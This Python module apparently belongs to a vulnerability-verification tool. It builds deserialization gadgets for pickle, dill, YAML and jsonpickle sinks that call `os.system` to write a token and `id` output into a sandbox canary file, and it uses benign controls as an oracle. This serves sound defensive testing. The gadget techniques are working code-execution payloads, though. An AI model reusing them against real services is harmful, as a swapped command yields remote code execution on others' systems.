"""Deserialization family verifier (verifier id ``deserialization``, family ``deserialization``).

Sinks (``descriptor.sink_family``): ``pickle-loads``/``pickle-load``, ``yaml-load`` (no safe loader),
``jsonpickle-decode``, ``dill-loads`` - any unsafe object-deserialisation call fed attacker data.

How a plan is chosen
    One native strategy per sink family (:data:`_BUILDERS`, keyed by ``descriptor.sink_family`` with a
    ``sink.call`` fallback): a harmless gadget that, when the loader instantiates it, runs exactly one
    no-op action and NOTHING else - writing this run's fresh token into a marker file under the sandbox
    canary directory via ``os.system("echo <token> > <path>")`` (the same harmless action and oracle
    kind as the command-injection verifier; the pickle/dill gadget is the standard
    ``__reduce__ -> (os.system, (cmd,))`` technique, the YAML gadget the equivalent
    ``!!python/object/apply:os.system [...]`` tag, the jsonpickle gadget its ``py/reduce`` form).  Binary
    payloads (pickle/dill) are base64-encoded for the wire (the request value is ASCII either way); YAML
    and jsonpickle payloads are carried as plain text, exactly as the route reads them (raw body, a
    base64/JSON-string field, or a cookie - :meth:`~pyspector.verify.families.base.PlanContext.request`
    places the value per the resolved request variant).

Invariants
    * The only side effect of a successful payload is the marker-file write, confined to the sandbox
      canary directory; nothing else is requested, read, written or deleted.
    * Oracle kind ``canary-file`` (see :mod:`pyspector.verify.families.command` for the identical
      evaluation scheme).  The negative control is a harmless object of the SAME serialisation format
      (a plain mapping) carrying a fresh control token as DATA, never as code: loading it can never
      create the marker.
    * ``precheck`` refuses an attempt whose marker already exists before the request is sent.

Python 3.9 compatible.
"""
from __future__ import annotations

import base64
import json
import pickle
import posixpath
from typing import Callable, Dict, List, Optional, Tuple, Union

from pyspector.findings.model import FindingDescriptor
from pyspector.verify.families.base import (
    EvalContext,
    EvalOutcome,
    FamilyVerifier,
    PlanContext,
    legitimate_control,
    negative_control,
    new_plan,
    shell_quote,
)
from pyspector.verify.models import ExploitPlan, OracleEvidence, OracleSpec

ORACLE_KIND = "canary-file"

Payload = Union[bytes, str]


def marker_action(token: str, path: str) -> str:
    """The injected action: write the run token and the identity the code runs as (``id``) into the marker file
    (canary directory only), so the report can show what the loaded object executed."""
    return "echo %s $(id) > %s" % (token, shell_quote(path))


# --------------------------------------------------------------------------------------------
# per-sink-family payload builders (harmless gadget / benign object)
# --------------------------------------------------------------------------------------------

def pickle_payload(token: str, path: str) -> bytes:
    """A pickle stream whose reconstruction runs :func:`marker_action` via ``os.system`` - the standard
    ``__reduce__`` technique.  Only the reduce tuple ``(os.system, (cmd,))`` is ever serialised; the
    gadget class itself is never part of the pickle stream."""
    import os

    class _Gadget:
        def __reduce__(self):
            return (os.system, (marker_action(token, path),))

    return pickle.dumps(_Gadget())


def pickle_benign_payload(control_token: str) -> bytes:
    return pickle.dumps({"status": "ok", "token": control_token})


def dill_payload(token: str, path: str) -> bytes:
    """``dill.loads`` is pickle-protocol compatible; the same reduce-based stream works unchanged."""
    return pickle_payload(token, path)


def dill_benign_payload(control_token: str) -> bytes:
    return pickle_benign_payload(control_token)


def yaml_payload(token: str, path: str) -> str:
    """``!!python/object/apply:os.system [...]`` - executed by ``yaml.load``/``yaml.unsafe_load`` with
    the default (unsafe) loader or ``Loader=yaml.Loader``/``UnsafeLoader``; rejected outright by
    ``yaml.safe_load`` (``ConstructorError``), which is exactly the safe-variant fixture's behaviour."""
    action = marker_action(token, path)
    return "!!python/object/apply:os.system [%s]" % json.dumps(action)


def yaml_benign_payload(control_token: str) -> str:
    return "status: ok\ntoken: %s\n" % control_token


def jsonpickle_payload(token: str, path: str) -> str:
    """jsonpickle's ``py/reduce`` form - the JSON-native equivalent of pickle's ``__reduce__``."""
    action = marker_action(token, path)
    return json.dumps({"py/reduce": [{"py/function": "os.system"}, {"py/tuple": [action]}]})


def jsonpickle_benign_payload(control_token: str) -> str:
    return json.dumps({"status": "ok", "token": control_token})


_BUILDERS: Dict[str, Callable[[str, str], Payload]] = {
    "pickle-loads": pickle_payload,
    "pickle-load": pickle_payload,
    "dill-loads": dill_payload,
    "yaml-load": yaml_payload,
    "jsonpickle-decode": jsonpickle_payload,
}
_BENIGN_BUILDERS: Dict[str, Callable[[str], Payload]] = {
    "pickle-loads": pickle_benign_payload,
    "pickle-load": pickle_benign_payload,
    "dill-loads": dill_benign_payload,
    "yaml-load": yaml_benign_payload,
    "jsonpickle-decode": jsonpickle_benign_payload,
}


def sink_family_of(descriptor: FindingDescriptor) -> str:
    """``descriptor.sink_family`` when it names a known loader, else a best-effort guess from the
    dotted call name (defends against a descriptor built without the catalog's normalised name)."""
    family = (descriptor.sink_family or "").strip().lower()
    if family in _BUILDERS:
        return family
    call = (descriptor.sink.call or "").lower()
    if "yaml" in call:
        return "yaml-load"
    if "jsonpickle" in call:
        return "jsonpickle-decode"
    if "dill" in call:
        return "dill-loads"
    if "pickle" in call:
        return "pickle-load" if call.rstrip().endswith(".load") else "pickle-loads"
    return family


def encode_for_wire(payload: Payload) -> str:
    """ASCII request value: base64 for a binary payload, unchanged for text."""
    if isinstance(payload, bytes):
        return base64.b64encode(payload).decode("ascii")
    return payload


# --------------------------------------------------------------------------------------------
# the verifier
# --------------------------------------------------------------------------------------------

class DeserializationVerifier(FamilyVerifier):
    id = "deserialization"
    families = ("deserialization",)
    oracle_kinds = (ORACLE_KIND,)

    def build_plans(self, ctx: PlanContext) -> List[ExploitPlan]:
        family = sink_family_of(ctx.descriptor)
        builder = _BUILDERS.get(family)
        benign_builder = _BENIGN_BUILDERS.get(family)
        if builder is None or benign_builder is None:
            ctx.notes.append("no harmless gadget is known for sink family %r" % (family,))
            return []
        variants = ctx.variants()
        plans: List[ExploitPlan] = []
        for variant in variants:
            if len(plans) >= ctx.limit:
                return plans
            plan = self._plan(ctx, builder, benign_builder, variant, family)
            if plan is not None:
                plans.append(plan)
        if not plans and not ctx.notes:
            ctx.notes.append("no request variant could carry a deserialisation payload for this route")
        return plans

    def _plan(self, ctx: PlanContext, builder: Callable[[str, str], Payload],
             benign_builder: Callable[[str], Payload], variant: str, family: str) -> Optional[ExploitPlan]:
        factory = ctx.canary_factory
        token = factory.token("deser").token
        control_token = factory.token("ctl").token
        marker_path = posixpath.join(ctx.canary_dir, "%s_deser.txt" % token)
        control_path = posixpath.join(ctx.canary_dir, "%s_ctl.txt" % control_token)
        value = encode_for_wire(builder(token, marker_path))
        benign_value = encode_for_wire(benign_builder(control_token))
        try:
            malicious = ctx.request(value, variant)
            negative = negative_control(ctx, benign_value, variant)
            legit = legitimate_control(ctx, benign_value, variant, expect_status=self.legitimate_expect())
        except Exception as exc:  # adapter cannot express this variant for the route
            ctx.notes.append("variant %r skipped: %s" % (variant, exc))
            return None
        oracle = OracleSpec(kind=ORACLE_KIND, params={
            "tokens": [token, control_token], "canary_dir": ctx.canary_dir, "marker_path": marker_path,
            "controls": {"negative": {"marker_path": control_path, "tokens": [control_token]}},
            # how the request values were built, so a replay can rebuild an encoded (base64) payload around
            # its re-minted token and canary directory (see rebind_payloads)
            "payload": {"sink_family": family, "token": token, "marker_path": marker_path, "value": value,
                        "control_token": control_token, "benign_value": benign_value},
        })
        return new_plan(ctx, verifier=self, request=malicious, oracle=oracle, controls=[negative, legit],
                        shape={"sink_family": family})

    def legitimate_expect(self) -> Optional[List[int]]:
        return None

    def explain(self, plan: ExploitPlan) -> Optional[str]:
        from pyspector.verify.presentation import describe_pickle, field_carrying

        recorded = plan.oracle.params.get("payload")
        if not isinstance(recorded, dict):
            return None
        family = str(recorded.get("sink_family") or "")
        value = str(recorded.get("value") or "")
        location, name = field_carrying(plan.request, value)
        where = "the %s%s" % (location, " `%s`" % name if name else "")
        action = marker_action(str(recorded.get("token")), str(recorded.get("marker_path")))
        if family in ("pickle-loads", "pickle-load", "dill-loads"):
            call = describe_pickle(value) or "os.system(%r)" % action
            return ("%s carries a base64 pickle that, when the server unpickles it, calls %s: it writes the run "
                    "token and the output of `id` into a sandbox canary file" % (where, call))
        if family == "yaml-load":
            return ("%s carries YAML whose `!!python/object/apply:os.system` tag runs `%s` when the server loads it"
                    % (where, action))
        if family == "jsonpickle-decode":
            return "%s carries a jsonpickle `py/reduce` object that runs `%s` when the server decodes it" % (where, action)
        return None

    def rebind_payloads(self, plan: ExploitPlan, rebind: Callable[[str], str]) -> List[Tuple[str, str]]:
        """Rebuild the base64 (pickle/dill) gadget and benign object around the replay's token and marker path:
        substring rebinding cannot reach them inside the encoding.  Text payloads (YAML, jsonpickle) carry the
        token in clear and need nothing here."""
        recorded = plan.oracle.params.get("payload")
        if not isinstance(recorded, dict):
            return []
        family = str(recorded.get("sink_family") or "")
        builder, benign_builder = _BUILDERS.get(family), _BENIGN_BUILDERS.get(family)
        pairs: List[Tuple[str, str]] = []
        token, marker_path, value = recorded.get("token"), recorded.get("marker_path"), recorded.get("value")
        if builder is not None and token and marker_path and value:
            payload = builder(rebind(str(token)), rebind(str(marker_path)))
            if isinstance(payload, bytes):
                pairs.append((str(value), encode_for_wire(payload)))
        control_token, benign_value = recorded.get("control_token"), recorded.get("benign_value")
        if benign_builder is not None and control_token and benign_value:
            benign = benign_builder(rebind(str(control_token)))
            if isinstance(benign, bytes):
                pairs.append((str(benign_value), encode_for_wire(benign)))
        return pairs

    # -- evaluation (identical scheme to the command-injection verifier's canary-file oracle) --------
    def precheck(self, ctx: EvalContext) -> Optional[str]:
        path = ctx.params.get("marker_path") if ctx.control is None else ctx.control_params().get("marker_path")
        if path and ctx.run.file_exists(path):
            return "marker file %r already exists before this attempt" % path
        return None

    def evaluate(self, ctx: EvalContext) -> EvalOutcome:
        params = ctx.params if ctx.control is None else ctx.control_params()
        path = params.get("marker_path")
        tokens = [str(t) for t in (params.get("tokens") or [])]
        token = tokens[0] if tokens else None
        if not path:
            return EvalOutcome(False, OracleEvidence(kind=ORACLE_KIND, observed=False,
                                                      detail="no marker path recorded"))
        exists = ctx.run.file_exists(path)
        content_ok = True
        if exists and token:
            data = ctx.run.read_file(path)
            content_ok = data is not None and token.encode("utf-8") in data
        observed = bool(exists and content_ok)
        detail = "marker %s %s" % (path, "found" if observed else ("absent" if not exists else
                                                                     "did not carry the token"))
        return EvalOutcome(observed, OracleEvidence(kind=ORACLE_KIND, observed=observed, detail=detail,
                                                    data={"path": path}))


VERIFIER = DeserializationVerifier()
